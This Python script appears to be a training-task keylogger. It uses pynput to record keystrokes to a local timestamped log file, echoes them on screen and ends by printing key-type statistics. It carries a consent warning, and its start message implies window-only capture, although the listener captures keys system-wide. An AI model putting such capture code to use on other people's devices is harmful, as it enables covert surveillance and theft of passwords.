"""
Basic Key Logger - Arch Technologies, Task 2

Simulates a key logger in a controlled, safe environment: it captures
keystrokes typed on THIS machine, in THIS session, logs them to a local
text file with timestamps, and prints a short summary of what kind of
keys were pressed.

Run only on your own machine, with your own knowledge. Never install this
on a device that is not yours, or without the owner's consent: capturing
another person's keystrokes without permission is illegal in most places.
Press Esc at any time to stop and save the log.
"""
from datetime import datetime
from collections import Counter
from pynput import keyboard

LOG_FILE = "keylog.txt"

stats = Counter()
buffer = []          # letters/numbers typed since the last word boundary
log_fh = None


def flush_word():
    """Write the buffered word (if any) to the log as one entry."""
    if buffer:
        word = "".join(buffer)
        write_entry(word)
        buffer.clear()


def write_entry(text):
    """Write one timestamped entry to the screen and the log file."""
    line = f"[{datetime.now():%Y-%m-%d %H:%M:%S}] {text}"
    print(line)
    if log_fh:
        log_fh.write(line + "\n")
        log_fh.flush()


def key_to_text(key):
    """Turn a pynput key event into a readable label, and count its kind."""
    # key.char exists for ordinary keys, but can be None for some special
    # keys (e.g. Print Screen, some media/numpad keys) instead of raising
    # AttributeError, so check the value, not just the attribute.
    char = getattr(key, "char", None)
    if char is not None:
        stats["characters"] += 1
        return char

    if key == keyboard.Key.space:
        stats["words"] += 1
        return " "
    if key == keyboard.Key.enter:
        stats["enter"] += 1
        return "[ENTER]"
    if key == keyboard.Key.backspace:
        stats["backspace"] += 1
        return "[BACKSPACE]"

    stats["special_keys"] += 1
    name = getattr(key, "name", None) or str(key).replace("Key.", "")
    return f"[{name.upper()}]"


def on_press(key):
    stats["total_keys"] += 1
    text = key_to_text(key)

    if key == keyboard.Key.esc:
        return False  # stops the listener

    if text in (" ", "[ENTER]"):
        flush_word()
        write_entry(text)
    elif text == "[BACKSPACE]":
        if buffer:
            buffer.pop()
    elif len(text) == 1:
        buffer.append(text)
    else:
        flush_word()
        write_entry(text)


def main():
    global log_fh
    log_fh = open(LOG_FILE, "a", encoding="utf-8")
    log_fh.write(f"\n===== Session started {datetime.now():%Y-%m-%d %H:%M:%S} =====\n")

    print("Key logger running. Type anywhere in this window. Press Esc to stop.")
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

    flush_word()
    print("\n===== Summary =====")
    print(f"Total keys pressed : {stats['total_keys']}")
    print(f"Character keys     : {stats['characters']}")
    print(f"Words (space-separated): {stats['words']}")
    print(f"Enter pressed      : {stats['enter']}")
    print(f"Backspace pressed  : {stats['backspace']}")
    print(f"Other special keys : {stats['special_keys']}")
    log_fh.write(f"===== Session ended {datetime.now():%Y-%m-%d %H:%M:%S} =====\n")
    log_fh.close()
    print(f"\nLog saved to {LOG_FILE}")


if __name__ == "__main__":
    main()